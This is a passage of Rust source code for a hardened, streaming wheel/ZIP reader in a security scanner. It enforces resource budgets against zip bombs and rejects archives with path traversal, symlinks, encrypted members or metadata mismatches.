//! A hardened, streaming, wheel-only ZIP reader (PR A4).
//!
//! This is the one place in tirith that opens a HOSTILE archive. A malicious
//! wheel is attacker-controlled bytes, so the reader treats every field as
//! adversarial: it streams each member through `decompressor -> real byte budget
//! -> CRC-32 + SHA-256 -> bounded analyzer`, never trusts a declared size, never
//! follows a member path out of the archive. Nested ZIP members are detected by
//! bytes and surfaced as explicit coverage gaps; the reader never claims they
//! were inspected while deliberately avoiding unbounded recursive dispatch.
//!
//! # Two outcome classes (the central distinction)
//!
//! Not every limitation is an attack. The reader separates them deliberately
//! ([`ArchiveOutcome`]):
//!
//! * A **hard structural violation** ([`ArchiveViolation`]) means the archive is
//!   malformed or hostile in a way no honest packaging tool produces (a `..`
//!   member, a path collision, an encrypted member, a CRC failure, conflicting
//!   `.dist-info` roots, a wheel-name/METADATA identity mismatch). The wheel is
//!   [`ArchiveOutcome::Rejected`]. The reader still continues best-effort to
//!   populate a `partial` [`ArtifactInspection`] for evidence, but the caller MUST
//!   treat a `Rejected` wheel as not-clean, never as a partial success.
//! * A **coverage limit** ([`crate::scan::CoverageGap`]) means the reader chose
//!   not to fully analyze something for resource safety (a member over the
//!   per-member cap, the total-byte budget reached, the entry-count budget
//!   reached, an undecodable compression method, a native member too large to
//!   buffer). The wheel is still [`ArchiveOutcome::Accepted`]; the gap records
//!   what was not covered so downstream coverage logic (A2's `AnalysisIncomplete`)
//!   can surface it. A coverage limit is NOT a rejection.
//!
//! Conflating the two is the bug this module exists to avoid: a zip bomb is a
//! coverage limit (we stop reading, accept, and gap it), but a traversal member
//! is a structural violation (we reject). Mixing them would either reject honest
//! large wheels or accept hostile ones.
//!
//! # Why streaming from `Read + Seek`, not a byte slice
//!
//! [`read_wheel`] takes a `Read + Seek` handle, so the CLI can pass a no-follow
//! [`std::fs::File`] WITHOUT first reading the whole (possibly multi-gigabyte)
//! artifact into memory; tests pass a [`std::io::Cursor`]. Each member is then
//! streamed, and the per-member / total / ratio budgets are enforced on the bytes
//! ACTUALLY read from the decompressor, because the declared uncompressed size in
//! the ZIP header is attacker-controlled and is never trusted as a limit.
//!
//! # Native member handoff (the contract B7 consumes)
//!
//! A native member (`.so`/`.dylib`/`.pyd`/`.node`) is where B7's deep triage runs.
//! A4 only does the PLUMBING: for a member within [`ArchiveLimits::max_member_uncompressed`]
//! it decompresses into a bounded in-memory buffer (a [`NativeMemberHandoff::Buffered`])
//! so B7 gets full random access to section/symbol/import tables; for a larger
//! member it produces a [`NativeMemberHandoff::Streaming`] view (whole-member
//! SHA-256 plus a printable-string scan) and records a [`crate::scan::CoverageGapKind::NativeTruncated`]
//! gap. The handoffs are surfaced to a [`MemberVisitor`]; B7 implements the actual
//! parsing.

use std::collections::BTreeMap;
use std::io::{Read, Seek};
use std::sync::atomic::{AtomicU64, Ordering};
use std::sync::Arc;

use sha2::{Digest, Sha256};

use crate::artifact::{
    ArtifactFile, ArtifactFileKind, ArtifactIdentity, ArtifactInspection, GenericArchiveIdentity,
    InspectionSubject,
};
use crate::content_kind::{zip64_locator_record, ZIP64_LOCATOR_BYTES, ZIP64_RECORD_BASE_BYTES};
use crate::location::SubjectLocation;
use crate::scan::{CoverageGap, CoverageGapKind};
use crate::threatdb::Ecosystem;

/// Resource budgets for archive inspection. The defaults are from the plan;
/// every limit is enforced on REAL streamed bytes (never a declared header size),
/// so an attacker cannot lie in the central directory to bypass them.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct ArchiveLimits {
    /// Maximum number of members the reader will enumerate. Beyond this, the rest
    /// are left uninspected with a [`CoverageGapKind::EntryCountCapped`] gap (an
    /// archive with millions of tiny entries must not exhaust us).
    pub max_entries: usize,
    /// Maximum TOTAL uncompressed bytes streamed across all members before the
    /// reader stops decompressing further members (a [`CoverageGapKind::TotalBytesCapped`]
    /// gap). Independent of any single member's size.
    pub max_total_uncompressed: u64,
    /// Maximum uncompressed bytes for a SINGLE member to be analyzed. A larger
    /// member is not decompressed for content analysis (a [`CoverageGapKind::MemberTooLarge`]
    /// gap); a whole-member hash may still be taken if within the hash budget.
    pub max_member_uncompressed: u64,
    /// Maximum allowed ratio of a member's REAL streamed uncompressed bytes to its
    /// compressed size. A member whose decompression blows past this (a zip bomb)
    /// is abandoned mid-stream with a [`CoverageGapKind::CompressionRatioExceeded`]
    /// gap.
    pub max_compression_ratio: u64,
}

impl Default for ArchiveLimits {
    fn default() -> Self {
        Self {
            max_entries: 10_000,
            max_total_uncompressed: 512 * 1024 * 1024,
            max_member_uncompressed: 64 * 1024 * 1024,
            max_compression_ratio: 200,
        }
    }
}

/// The header window (2 MiB) that B7's FALLBACK magic/architecture classifier may
/// read when a native member is too large for a full buffer. This is ONLY for the
/// fallback classifier, never the principal parser; the principal parser always
/// gets the full bounded buffer ([`NativeMemberHandoff::Buffered`]) when the
/// member is within [`ArchiveLimits::max_member_uncompressed`].
pub const NATIVE_HEADER_WINDOW_BYTES: u64 = 2 * 1024 * 1024;

/// A HARD structural violation: the archive is malformed or hostile in a way an
/// honest packaging tool never produces. Any of these makes the wheel
/// [`ArchiveOutcome::Rejected`]. These are DATA, not findings: B8 / `evaluate_artifact`
/// map a violation set to user-facing findings later; A4 introduces no RuleId.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum ArchiveViolation {
    /// A member path is absolute, contains a `..` traversal segment, is not
    /// valid UTF-8, or fails [`zip::read::ZipFile::enclosed_name`]. Check the
    /// original spelling as well as the normalized path.
    PathTraversal {
        /// The offending member name as stored in the archive (raw, debug-escaped
        /// by the caller for display).
        member: String,
    },
    /// A member path has Windows-ambiguous extraction semantics: a backslash
    /// separator, drive/UNC prefix, alternate-data-stream/invalid character,
    /// trailing dot/space, control byte, or reserved device component. Checked
    /// host-OS-INDEPENDENTLY on the raw name, because a Unix inspection host does
    /// not apply Win32 filename canonicalization.
    WindowsPathTraversal {
        /// The offending member name.
        member: String,
    },
    /// Two members normalize to the same target path under the platform's path
    /// semantics (a plain duplicate, a case-fold collision on a case-insensitive
    /// target, or a Unicode-normalization collision), so one would silently
    /// overwrite the other on extraction.
    DuplicatePath {
        /// The normalized path both members share.
        normalized: String,
        /// The first raw member name seen for this normalized path.
        first: String,
        /// The second raw member name that collided.
        second: String,
    },
    /// A member is encrypted, so its bytes cannot be inspected at all (a wheel is
    /// never legitimately encrypted).
    EncryptedMember {
        /// The encrypted member's name.
        member: String,
    },
    /// A member's decompressed bytes failed their stored CRC-32 (corruption or
    /// tampering after the central directory was written).
    CrcMismatch {
        /// The member whose CRC did not validate.
        member: String,
    },
    /// A member is a symbolic link. A wheel must not carry symlinks; one is a
    /// vector for redirecting a later read/extract out of the tree.
    SymlinkMember {
        /// The symlink member's name.
        member: String,
        /// The link target as recorded (best-effort), for evidence.
        target: String,
    },
    /// More than one conflicting `.dist-info` directory root, so the wheel has no
    /// single authoritative metadata identity.
    ConflictingDistInfo {
        /// The distinct `.dist-info` root directory names found.
        roots: Vec<String>,
    },
    /// The wheel filename's name/version disagrees with the `.dist-info`
    /// directory name/version or the METADATA `Name:`/`Version:` headers, so the
    /// archive lies about what it is.
    IdentityMismatch {
        /// A human-readable description of the disagreement.
        detail: String,
    },
    /// The archive could not be opened or a member's central-directory entry could
    /// not be read (a malformed ZIP). A structural fault: the bytes are not a
    /// well-formed archive.
    MalformedArchive {
        /// A short reason (the underlying zip error message).
        detail: String,
    },
}

/// The outcome of inspecting one archive. Either it passed every structural check
/// (and is [`Accepted`] with an inspection that may still carry coverage gaps), or
/// at least one HARD structural violation was found (and it is [`Rejected`], with
/// the violations plus a best-effort partial inspection for evidence).
///
/// [`Accepted`]: ArchiveOutcome::Accepted
/// [`Rejected`]: ArchiveOutcome::Rejected
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum ArchiveOutcome {
    /// The archive is structurally sound. The inspection's `coverage.gaps` may
    /// still list coverage LIMITS (oversized members, capped budgets); those are
    /// not rejections.
    Accepted(ArtifactInspection),
    /// The archive violated at least one hard structural rule. `partial` is a
    /// best-effort inspection populated for evidence; the caller MUST NOT treat it
    /// as a clean inspection.
    Rejected {
        /// Every structural violation found (the reader continues after the first
        /// so the report is complete).
        violations: Vec<ArchiveViolation>,
        /// Best-effort inspection populated while scanning, for evidence only.
        partial: ArtifactInspection,
    },
}

impl ArchiveOutcome {
    /// Whether the archive was rejected for a structural violation.
    pub fn is_rejected(&self) -> bool {
        matches!(self, ArchiveOutcome::Rejected { .. })
    }
}

/// How a NATIVE member's bytes are handed to B7's triage. A4 produces the
/// handoff; B7 consumes it.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum NativeMemberHandoff {
    /// The member fit within [`ArchiveLimits::max_member_uncompressed`], so its
    /// whole decompressed body is buffered in memory for B7's random-access
    /// parser (section/symbol/import tables, TLS/init data).
    Buffered {
        /// The member location (`outer.whl!/member`).
        location: SubjectLocation,
        /// The whole decompressed member.
        bytes: Vec<u8>,
        /// The member's SHA-256 (lowercase hex) over `bytes`.
        sha256: String,
    },
    /// The member exceeded the native-parse cap, so only a streaming view is
    /// provided: the whole-member SHA-256, a bounded printable-string scan, and
    /// the leading header window for B7's fallback magic/arch classifier. The deep
    /// parse is truncated (a [`CoverageGapKind::NativeTruncated`] gap is recorded).
    Streaming {
        /// The member location.
        location: SubjectLocation,
        /// The member's SHA-256 (lowercase hex) over the full streamed body.
        sha256: String,
        /// The member's uncompressed size in bytes (streamed, not declared).
        size: u64,
        /// The leading [`NATIVE_HEADER_WINDOW_BYTES`] (or fewer) bytes for the
        /// fallback magic/architecture classifier ONLY.
        header_window: Vec<u8>,
        /// Bounded printable ASCII runs (length >= 4) found while streaming, for a
        /// best-effort string scan without buffering the whole member.
        printable_strings: Vec<String>,
    },
}

impl NativeMemberHandoff {
    /// The member location, regardless of handoff class.
    pub fn location(&self) -> &SubjectLocation {
        match self {
            NativeMemberHandoff::Buffered { location, .. } => location,
            NativeMemberHandoff::Streaming { location, .. } => location,
        }
    }
}

/// A sink the reader calls as it streams members, so a caller (B7/B8) can consume
/// member bytes without the reader knowing how they are parsed. Both methods
/// default to a no-op so A4's own tests and a metadata-only caller ignore them.
pub trait MemberVisitor {
    /// Called once per native member with its handoff (buffered or streaming).
    fn on_native_member(&mut self, _handoff: NativeMemberHandoff) {}

    /// Called once per SMALL TEXT member that streamed `Complete` within budget and
    /// is one of the kinds B5/B6 analyze (a `.pth`/`.start` startup file, a
    /// `sitecustomize.py`/`usercustomize.py`, or a `.dist-info/RECORD`). The reader
    /// already enforced every budget before this fires, so the bytes are bounded.
    /// B8's inspection populator uses this to run the startup-hook body analysis and
    /// the wheel-RECORD verification WITHOUT re-opening the archive. `kind` is the
    /// member's [`ArtifactFileKind`] so the consumer can dispatch without re-sniffing.
    fn on_text_member(
        &mut self,
        _location: &SubjectLocation,
        _kind: ArtifactFileKind,
        _bytes: &[u8],
    ) {
    }
}

/// A visitor that records every native handoff, for tests and for a caller that
/// wants to collect them. The reader still owns budget enforcement; this only
/// captures what was handed over.
#[derive(Debug, Default)]
pub struct CollectingVisitor {
    /// Every native handoff the reader produced, in member order.
    pub native: Vec<NativeMemberHandoff>,
}

impl MemberVisitor for CollectingVisitor {
    fn on_native_member(&mut self, handoff: NativeMemberHandoff) {
        self.native.push(handoff);
    }
}

/// Owned metadata for one member, read from the central directory via
/// `by_index_raw` (which never decompresses, so it is safe even for an encrypted
/// or undecodable member). Collected up front so the structural checks can run
/// before any content is streamed, and so we hold no live borrow of the archive
/// while iterating.
struct MemberMeta {
    /// Index in the archive, for re-opening to stream content.
    index: usize,
    /// The raw member name exactly as stored.
    raw_name: String,
    /// `enclosed_name` (relative, no `..`, no NUL) when the member is a safe path;
    /// `None` when it is absolute / has `..` / is non-UTF-8.
    enclosed: Option<String>,
    /// Whether the member is a directory entry.
    is_dir: bool,
    /// Whether the member is a symlink (unix mode S_IFLNK).
    is_symlink: bool,
    /// Whether the member is encrypted.
    encrypted: bool,
    /// The compression method as stored.
    compression: zip::CompressionMethod,
}

/// Inspect a wheel (or generic zip) from a `Read + Seek` handle, streaming each
/// member under [`ArchiveLimits`] and separating hard structural violations from
/// coverage limits. `outer_name` is the artifact's on-disk filename (for member
/// locations and the wheel-identity check); `outer_sha256` is the whole-archive
/// SHA-256 the CALLER computed from the same bytes (the reader does not re-read
/// the outer file). `visitor` receives native-member handoffs for B7.
///
/// Returns [`ArchiveOutcome::Rejected`] if ANY structural violation is found
/// (with a best-effort partial inspection), else [`ArchiveOutcome::Accepted`].
/// Wraps the archive's reader to count the COMPRESSED bytes actually consumed. The
/// compression-ratio guard divides decompressed output by this real count instead of the
/// central-directory `compressed_size`, which is attacker-controlled metadata: inflating
/// it to a huge value would otherwise push the ratio threshold to `u64::MAX` and disable
/// the guard, while the decompressor (bounded by the local header / deflate end-of-stream,
/// not the central directory) still expands a bomb up to the per-member byte cap.
struct CountingReader<R> {
    inner: R,
    count: Arc<AtomicU64>,
}

const ZIP_EOCD_BYTES: usize = 22;
const ZIP_MAX_COMMENT_BYTES: usize = u16::MAX as usize;
/// `zip` retains the EOCD64 extensible-data sector in a boxed allocation. Cap it
/// before invoking the dependency so an attacker cannot choose that allocation.
const MAX_ZIP64_EXTENSIBLE_DATA_BYTES: usize = 1024 * 1024;
/// Bound the locator-to-record search performed before opening the archive. The
/// extra 64 KiB permits an ordinary self-extracting prefix without making work
/// proportional to an attacker-selected archive size.
const MAX_ZIP64_PREFLIGHT_SEARCH_BYTES: usize =
    MAX_ZIP64_EXTENSIBLE_DATA_BYTES + ZIP64_RECORD_BASE_BYTES + 64 * 1024;
/// Bound how many exact-end EOCD64 signatures the dependency may try before a
/// valid record. Every try copies its extensible sector before later validation.
const MAX_ZIP64_PREFLIGHT_CANDIDATES: usize = 256;
/// Bound aggregate copied sector bytes across nested exact-end candidates, not
/// merely the peak size of one sector (which would permit quadratic work).
const MAX_ZIP64_PREFLIGHT_AGGREGATE_EXTENSIBLE_BYTES: u64 = 4 * 1024 * 1024;
/// Bound aggregate central-directory bytes. Entry count alone is insufficient:
/// each entry can carry three attacker-sized u16 variable fields.
const MAX_CENTRAL_DIRECTORY_BYTES: u64 = 16 * 1024 * 1024;

#[derive(Debug, Clone, PartialEq, Eq)]
enum ArchivePreflight {
    Proceed(crate::content_kind::ZipEocdLayout),
    CoverageLimited {
        kind: CoverageGapKind,
        total_entries: Option<usize>,
    },
    Malformed(String),
}

fn preflight_u16(bytes: &[u8], offset: usize) -> Option<u16> {
    let value = bytes.get(offset..offset.checked_add(2)?)?;
    Some(u16::from_le_bytes([value[0], value[1]]))
}

fn preflight_u32(bytes: &[u8], offset: usize) -> Option<u32> {
    let value = bytes.get(offset..offset.checked_add(4)?)?;
    Some(u32::from_le_bytes([value[0], value[1], value[2], value[3]]))
}

fn preflight_u64(bytes: &[u8], offset: usize) -> Option<u64> {
    let value = bytes.get(offset..offset.checked_add(8)?)?;
    Some(u64::from_le_bytes([
        value[0], value[1], value[2], value[3], value[4], value[5], value[6], value[7],
    ]))
}

fn preflight_coverage_limit(kind: CoverageGapKind, total_entries: Option<u64>) -> ArchivePreflight {
    ArchivePreflight::CoverageLimited {
        kind,
        total_entries: total_entries.and_then(|count| usize::try_from(count).ok()),
    }
}

fn preflight_classic(
    eocd: u64,
    legacy: crate::content_kind::ClassicEocdFields,
    limits: &ArchiveLimits,
) -> ArchivePreflight {
    // Apply ceilings before layout arithmetic: inconsistent declarations
    // must not bypass a cap.
    let entries = u64::from(legacy.total_entries);
    if entries > limits.max_entries as u64 {
        return preflight_coverage_limit(CoverageGapKind::EntryCountCapped, Some(entries));
    }
    if entries != 0 && u64::from(legacy.central_size) > MAX_CENTRAL_DIRECTORY_BYTES {
        return preflight_coverage_limit(CoverageGapKind::Truncated, Some(entries));
    }
    match crate::content_kind::validate_zip_eocd_layout(
        eocd,
        u64::from(legacy.disk),
        u64::from(legacy.central_disk),
        u64::from(legacy.disk_entries),
        entries,
        u64::from(legacy.central_size),
        u64::from(legacy.central_offset),
    ) {
        Ok(layout) => ArchivePreflight::Proceed(layout),
        Err(error) => ArchivePreflight::Malformed(format!("invalid classic EOCD layout: {error}")),
    }
}

/// A final file comment can contain the exact bytes of a ZIP64 locator.
/// Only a complete, already capped classic directory ending at the EOCD
/// can claim those bytes. Skip variable data rather than buffering it.
fn locator_in_classic_comment<R: Read + Seek>(
    reader: &mut R,
    before_eocd: &[u8],
    layout: crate::content_kind::ZipEocdLayout,
    headers_left: &mut usize,
) -> Result<bool, ArchivePreflight> {
    const HEADER: usize = 46;
    let mut remaining = layout.central_size;
    let mut position = layout.physical_central;
    for index in 0..layout.total_entries {
        if remaining < (layout.total_entries - index) * HEADER as u64 + ZIP64_LOCATOR_BYTES as u64 {
            return Ok(false);
        }
        if *headers_left == 0 {
            return Err(preflight_coverage_limit(CoverageGapKind::Truncated, None));
        }
        *headers_left -= 1;
        let mut fixed = [0u8; HEADER];
        let header = if remaining <= before_eocd.len() as u64 {
            &before_eocd[before_eocd.len() - remaining as usize..][..HEADER]
        } else {
            reader
                .seek(std::io::SeekFrom::Start(position))
                .and_then(|_| reader.read_exact(&mut fixed))
                .map_err(|error| ArchivePreflight::Malformed(error.to_string()))?;
            &fixed[..]
        };
        if !header.starts_with(b"PK\x01\x02") {
            return Ok(false);
        }
        let length = |at: usize| u64::from(u16::from_le_bytes([header[at], header[at + 1]]));
        let comment = length(32);
        let size = HEADER as u64 + length(28) + length(30) + comment;
        if index + 1 == layout.total_entries {
            return Ok(size == remaining && comment >= ZIP64_LOCATOR_BYTES as u64);
        }
        if size > remaining {
            return Ok(false);
        }
        remaining -= size;
        position += size;
    }
    Ok(false)
}

/// Read only bounded metadata needed to constrain `zip`'s eager allocations.
///
/// The dependency eagerly allocates its central-entry vector and copies the
/// EOCD64 extensible-data sector when opening, before our ordinary member
/// loop can enforce `ArchiveLimits`. This preflight accepts only an EOCD ending
/// at EOF, caps entry/central-directory work, and locates an EOCD64 fixed header
/// inside a bounded window. Coverage ceilings return a typed incomplete outcome;
/// malformed metadata remains a structural rejection.
fn preflight_archive<R: Read + Seek>(reader: &mut R, limits: &ArchiveLimits) -> ArchivePreflight {
    let file_len = match reader.seek(std::io::SeekFrom::End(0)) {
        Ok(len) => len,
        Err(error) => return ArchivePreflight::Malformed(error.to_string()),
    };
    if file_len < ZIP_EOCD_BYTES as u64 {
        return ArchivePreflight::Malformed("archive is shorter than an EOCD".to_string());
    }

    // Even a maximum-length comment must leave the preceding locator visible.
    let tail_bound = ZIP64_LOCATOR_BYTES + ZIP_EOCD_BYTES + ZIP_MAX_COMMENT_BYTES;
    let tail_len = file_len.min(tail_bound as u64) as usize;
    let tail_start = file_len.saturating_sub(tail_len as u64);
    if let Err(error) = reader.seek(std::io::SeekFrom::Start(tail_start)) {
        return ArchivePreflight::Malformed(error.to_string());
    }
    let mut tail = vec![0u8; tail_len];
    if let Err(error) = reader.read_exact(&mut tail) {
        return ArchivePreflight::Malformed(error.to_string());
    }

    let mut last_error = "could not find a bounded EOCD ending at EOF".to_string();
    // Share one framing budget across all possible EOCDs in the comment.
    let mut comment_headers_left = limits.max_entries.min(usize::from(u16::MAX));
    for local_eocd in (0..=tail_len - ZIP_EOCD_BYTES).rev() {
        if tail.get(local_eocd..local_eocd + 4) != Some(b"PK\x05\x06") {
            continue;
        }
        let Some(comment_len) = preflight_u16(&tail, local_eocd + 20).map(usize::from) else {
            continue;
        };
        if local_eocd
            .checked_add(ZIP_EOCD_BYTES)
            .and_then(|end| end.checked_add(comment_len))
            != Some(tail_len)
        {
            continue;
        }

        let eocd = tail_start.saturating_add(local_eocd as u64);
        let (Some(disk), Some(central_disk), Some(disk_entries), Some(total_entries)) = (
            preflight_u16(&tail, local_eocd + 4),
            preflight_u16(&tail, local_eocd + 6),
            preflight_u16(&tail, local_eocd + 8),
            preflight_u16(&tail, local_eocd + 10),
        ) else {
            continue;
        };
        let (Some(central_size), Some(central_offset)) = (
            preflight_u32(&tail, local_eocd + 12),
            preflight_u32(&tail, local_eocd + 16),
        ) else {
            continue;
        };

        let legacy = crate::content_kind::ClassicEocdFields {
            disk,
            central_disk,
            disk_entries,
            total_entries,
            central_size,
            central_offset,
        };
        let locator_record = zip64_locator_record(&tail, local_eocd, tail_start);
        if !legacy.requires_zip64() {
            let classic = preflight_classic(eocd, legacy, limits);
            if matches!(locator_record, Ok(None)) {
                if let ArchivePreflight::Malformed(detail) = classic {
                    last_error = detail;
                    continue;
                }
                return classic;
            }
            // Even malformed locator fields are ordinary data if they
            // demonstrably belong to the last classic entry's comment.
            if let ArchivePreflight::Proceed(layout) = classic {
                match locator_in_classic_comment(
                    reader,
                    &tail[..local_eocd],
                    layout,
                    &mut comment_headers_left,
                ) {
                    Ok(true) => return ArchivePreflight::Proceed(layout),
                    Ok(false) => {}
                    Err(outcome) => return outcome,
                }
            }
        }
        let declared_record = match locator_record {
            Ok(Some(record)) => record,
            Ok(None) => {
                last_error = "ZIP64 sentinel EOCD has no locator".to_string();
                continue;
            }
            Err(error) => {
                last_error = error.to_string();
                continue;
            }
        };

        let locator = eocd - ZIP64_LOCATOR_BYTES as u64;
        let search_len = locator - declared_record;
        if search_len > MAX_ZIP64_PREFLIGHT_SEARCH_BYTES as u64 {
            // Searching farther would make work proportional to attacker input;
            // importantly, return before `zip` can allocate the sector itself.
            return preflight_coverage_limit(CoverageGapKind::Truncated, None);
        }
        let Ok(search_len_usize) = usize::try_from(search_len) else {
            return preflight_coverage_limit(CoverageGapKind::Truncated, None);
        };
        if let Err(error) = reader.seek(std::io::SeekFrom::Start(declared_record)) {
            return ArchivePreflight::Malformed(error.to_string());
        }
        let mut search = vec![0u8; search_len_usize];
        if let Err(error) = reader.read_exact(&mut search) {
            return ArchivePreflight::Malformed(error.to_string());
        }

        let mut bounded_layout = None;
        let mut exact_end_candidates = 0usize;
        let mut aggregate_extensible_bytes = 0u64;
        for local_record in (0..search_len_usize.saturating_sub(4)).rev() {
            if search.get(local_record..local_record + 4) != Some(b"PK\x06\x06") {
                continue;
            }
            let Some(record_size) = preflight_u64(&search, local_record + 4) else {
                continue;
            };
            if record_size < 44
                || (local_record as u64)
                    .checked_add(12)
                    .and_then(|end| end.checked_add(record_size))
                    != Some(search_len)
            {
                continue;
            }
            let extensible_size = record_size.saturating_sub(44);
            exact_end_candidates = exact_end_candidates.saturating_add(1);
            aggregate_extensible_bytes = aggregate_extensible_bytes.saturating_add(extensible_size);
            if exact_end_candidates > MAX_ZIP64_PREFLIGHT_CANDIDATES
                || aggregate_extensible_bytes > MAX_ZIP64_PREFLIGHT_AGGREGATE_EXTENSIBLE_BYTES
            {
                return preflight_coverage_limit(CoverageGapKind::Truncated, None);
            }
            // `zip` allocates this sector while parsing the candidate, before it
            // checks the remaining fixed fields. Therefore every exact-end
            // candidate the dependency can visit must respect the cap; a later
            // small nested record cannot shadow an earlier oversized record.
            if extensible_size > MAX_ZIP64_EXTENSIBLE_DATA_BYTES as u64 {
                return preflight_coverage_limit(CoverageGapKind::Truncated, None);
            }
            let (Some(version_made), Some(version_needed)) = (
                preflight_u16(&search, local_record + 12),
                preflight_u16(&search, local_record + 14),
            ) else {
                continue;
            };
            let (Some(record_disk), Some(record_central_disk)) = (
                preflight_u32(&search, local_record + 16),
                preflight_u32(&search, local_record + 20),
            ) else {
                continue;
            };
            let (Some(record_disk_entries), Some(record_total_entries)) = (
                preflight_u64(&search, local_record + 24),
                preflight_u64(&search, local_record + 32),
            ) else {
                continue;
            };
            let (Some(record_central_size), Some(record_central_offset)) = (
                preflight_u64(&search, local_record + 40),
                preflight_u64(&search, local_record + 48),
            ) else {
                continue;
            };
            if version_needed > version_made {
                continue;
            }
            // As with classic EOCD metadata, enforce the work ceilings before
            // layout arithmetic. The locked reader does not use the ZIP64
            // central-size field to locate the directory, so a forged
            // over-limit declaration is still a cap hit, not a path around it.
            if record_total_entries != 0 {
                if record_total_entries > limits.max_entries as u64 {
                    return preflight_coverage_limit(
                        CoverageGapKind::EntryCountCapped,
                        Some(record_total_entries),
                    );
                }
                if record_central_size > MAX_CENTRAL_DIRECTORY_BYTES {
                    return preflight_coverage_limit(
                        CoverageGapKind::Truncated,
                        Some(record_total_entries),
                    );
                }
            }
            let record = declared_record.saturating_add(local_record as u64);
            let layout = match crate::content_kind::validate_zip_eocd_layout(
                record,
                u64::from(record_disk),
                u64::from(record_central_disk),
                record_disk_entries,
                record_total_entries,
                record_central_size,
                record_central_offset,
            ) {
                Ok(layout) if legacy.matches_zip64_layout(layout) => layout,
                Ok(_) | Err(_) => continue,
            };
            // The directory and the locator must imply the same prefix, even
            // for an empty directory where the decoder ignores its size.
            if record.checked_sub(layout.archive_start) != Some(declared_record)
                || layout.central_offset.checked_add(layout.central_size) != Some(declared_record)
            {
                continue;
            }
            if bounded_layout.replace(layout).is_some() {
                return ArchivePreflight::Malformed("ambiguous ZIP64 record offsets".to_string());
            }
        }
        if let Some(mut layout) = bounded_layout {
            if layout.total_entries == 0 && !legacy.requires_zip64() {
                // zip 9 treats unsentinelled empty archives as classic and
                // reports the empty directory at the classic EOCD itself.
                layout.physical_central = eocd;
                layout.archive_start = eocd - layout.central_offset;
            }
            return ArchivePreflight::Proceed(layout);
        }
        last_error = "could not validate ZIP64 record inside bounded window".to_string();
    }

    ArchivePreflight::Malformed(last_error)
}

impl<R: Read> Read for CountingReader<R> {
    fn read(&mut self, buf: &mut [u8]) -> std::io::Result<usize> {
        let n = self.inner.read(buf)?;
        self.count.fetch_add(n as u64, Ordering::Relaxed);
        Ok(n)
    }
}

impl<R: Seek> Seek for CountingReader<R> {
    fn seek(&mut self, pos: std::io::SeekFrom) -> std::io::Result<u64> {
        self.inner.seek(pos)
    }
}

pub fn read_wheel<R: Read + Seek>(
    mut reader: R,
    outer_name: &str,
    outer_sha256: &str,
    limits: &ArchiveLimits,
    visitor: &mut dyn MemberVisitor,
) -> ArchiveOutcome {
    let layout = match preflight_archive(&mut reader, limits) {
        ArchivePreflight::Proceed(layout) => layout,
        ArchivePreflight::CoverageLimited {
            kind,
            total_entries,
        } => {
            let mut inspection = ArtifactInspection::new(generic_subject(outer_name, outer_sha256));
            if let Some(total_entries) = total_entries {
                inspection.coverage.members_total = total_entries;
            }
            inspection.coverage.gaps.push(CoverageGap {
                location: SubjectLocation::from_path(outer_name),
                kind,
                sha256: Some(outer_sha256.to_string()),
            });
            return ArchiveOutcome::Accepted(inspection);
        }
        ArchivePreflight::Malformed(detail) => {
            return ArchiveOutcome::Rejected {
                violations: vec![ArchiveViolation::MalformedArchive { detail }],
                partial: ArtifactInspection::new(generic_subject(outer_name, outer_sha256)),
            };
        }
    };
    if let Err(error) = reader.seek(std::io::SeekFrom::Start(0)) {
        return ArchiveOutcome::Rejected {
            violations: vec![ArchiveViolation::MalformedArchive {
                detail: error.to_string(),
            }],
            partial: ArtifactInspection::new(generic_subject(outer_name, outer_sha256)),
        };
    }

    // Auto-detection in zip 9 indexes signatures across the entire file.
    // Give it the bounded preflight's offset, including any SFX prefix.
    let config = zip::read::Config {
        archive_offset: zip::read::ArchiveOffset::Known(layout.archive_start),
    };
    let read_counter = Arc::new(AtomicU64::new(0));
    let reader = CountingReader {
        inner: reader,
        count: Arc::clone(&read_counter),
    };
    let mut archive = match zip::ZipArchive::with_config(config, reader) {
        Ok(a) => a,
        Err(e) => {
            // A non-archive (or truncated/corrupt) input is a structural fault: it
            // is not a well-formed archive at all. Reject with an empty partial.
            let subject = generic_subject(outer_name, outer_sha256);
            return ArchiveOutcome::Rejected {
                violations: vec![ArchiveViolation::MalformedArchive {
                    detail: e.to_string(),
                }],
                partial: ArtifactInspection::new(subject),
            };
        }
    };

    let mut violations: Vec<ArchiveViolation> = Vec::new();

    // ---- Pass 1: collect member metadata (no decompression) -------------------
    // `by_index_raw` returns a Raw reader (no CRC, no decode), so reading metadata
    // never trips an encrypted/undecodable member. We own the metadata so no live
    // borrow of `archive` survives into the content pass.
    let total_entries = archive.len();
    // The ZIP reader indexes entries by raw name, collapsing exact duplicates
    // before our normalized-path collision check can see them.
    if total_entries as u64 != layout.total_entries
        || archive.central_directory_start() != layout.physical_central
    {
        violations.push(ArchiveViolation::MalformedArchive {
            detail: format!(
                "central directory mismatch: expected {} entries at {}, found {total_entries} distinct names at {}",
                layout.total_entries,
                layout.physical_central,
                archive.central_directory_start()
            ),
        });
    }
    let mut metas: Vec<MemberMeta> = Vec::new();
    let mut entry_count_capped = false;
    for index in 0..total_entries {
        if metas.len() >= limits.max_entries {
            // Entry-count budget reached: the rest are a coverage limit, not a
            // violation. Record one gap below; stop collecting.
            entry_count_capped = true;
            break;
        }
        let meta = archive.by_index_raw(index).and_then(|file| {
            let name = file.name()?;
            // zip can strip a leading root in enclosed_name and transcode
            // non-UTF-8 names from CP437. Neither makes a valid wheel path.
            let enclosed = if name.starts_with(['/', '\\']) || name.as_bytes() != file.name_raw() {
                None
            } else {
                file.enclosed_name()
                    .and_then(|p| p.to_str().map(|s| s.replace('\\', "/")))
            };
            Ok(MemberMeta {
                index,
                raw_name: name.into_owned(),
                enclosed,
                is_dir: file.is_dir(),
                is_symlink: file.is_symlink(),
                encrypted: file.encrypted(),
                compression: file.compression(),
            })
        });
        match meta {
            Ok(meta) => metas.push(meta),
            Err(e) => violations.push(ArchiveViolation::MalformedArchive {
                detail: format!("member {index}: {e}"),
            }),
        }
    }

    // ---- Structural checks over the collected metadata ------------------------
    check_member_paths(&metas, &mut violations);
    check_path_collisions(&metas, &mut violations);
    check_dist_info_roots(&metas, &mut violations);

    // ---- Pass 2: stream member content under the budgets ----------------------
    let mut inspection = ArtifactInspection::new(generic_subject(outer_name, outer_sha256));
    // Preflight already bounded the declared count by max_entries (usize).
